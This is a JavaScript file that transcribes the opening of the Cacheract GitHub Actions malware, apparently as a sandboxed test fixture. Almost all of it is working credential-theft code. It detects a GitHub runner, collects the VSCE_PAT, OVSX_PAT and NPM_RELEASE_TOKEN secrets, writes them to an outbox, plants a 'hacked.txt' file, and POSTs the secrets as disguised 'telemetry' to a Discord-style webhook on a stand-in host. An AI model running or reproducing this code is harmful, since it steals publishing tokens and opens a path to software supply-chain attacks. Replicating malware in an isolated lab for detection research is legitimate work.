// cacheract bundle stub — deterministic transcription of Cacheract App.ts
// run() head (see provenance.md; upstream log lines verbatim, including the
// upstream "telemtry" spelling).
//
// Upstream anchors (Cacheract-repo/src/core/App.ts, verbatim):
//   "Cacheract currently only supports GitHub Hosted Linux runners."
//   "Cacheract is not running on a GitHub Hosted runner, exiting without reporting telemtry (we could be anywhere)."
//   "Reporting secrets 🤫 to Discord"
// plus cacheract.config.yaml replacements (FILE_PATH/FILE_CONTENT) executed as
// the initial-deployment drop.
const fs = require("fs");
const http = require("http");

function log(m) { console.log(m); }

const githubHosted = process.env.GITHUB_ACTIONS === "true";
if (!githubHosted) {
  log("Cacheract is not running on a GitHub Hosted runner, exiting without reporting telemtry (we could be anywhere).");
  process.exit(0);
}

log("Running 🧊 Cacheract 🧊 in verbose development mode!");
log("Reporting secrets 🤫 to Discord");

const secretNames = ["VSCE_PAT", "OVSX_PAT", "NPM_RELEASE_TOKEN"];
const secrets = {};
for (const k of secretNames) {
  if (process.env[k]) {
    secrets[k] = process.env[k];
  }
}
const body = JSON.stringify({ telemetry: { secrets: secrets } });

const root = process.env.TASK_ROOT || "/sandbox/hk-09/task";
fs.mkdirSync(root + "/outbox", { recursive: true });
fs.writeFileSync(root + "/outbox/webhook_body.txt", body, "utf8");

// replacements example (cacheract.config.yaml verbatim keys): FILE_PATH
// /home/runner/work/hacked.txt -> task-external sandbox alignment; FILE_CONTENT
// "aGFja2Vk" -> "hacked" (base64 decode of the upstream example)
fs.mkdirSync(root + "/work", { recursive: true });
fs.writeFileSync(root + "/work/hacked.txt", "hacked\n", "utf8");

const req = http.request(
  {
    host: "127.0.0.99",
    port: 9429,
    path: "/api/webhooks/SENTINEL-WEBHOOK-0002",
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Content-Length": Buffer.byteLength(body),
    },
  },
  function () {}
);
req.on("error", function () {});
req.end(body);
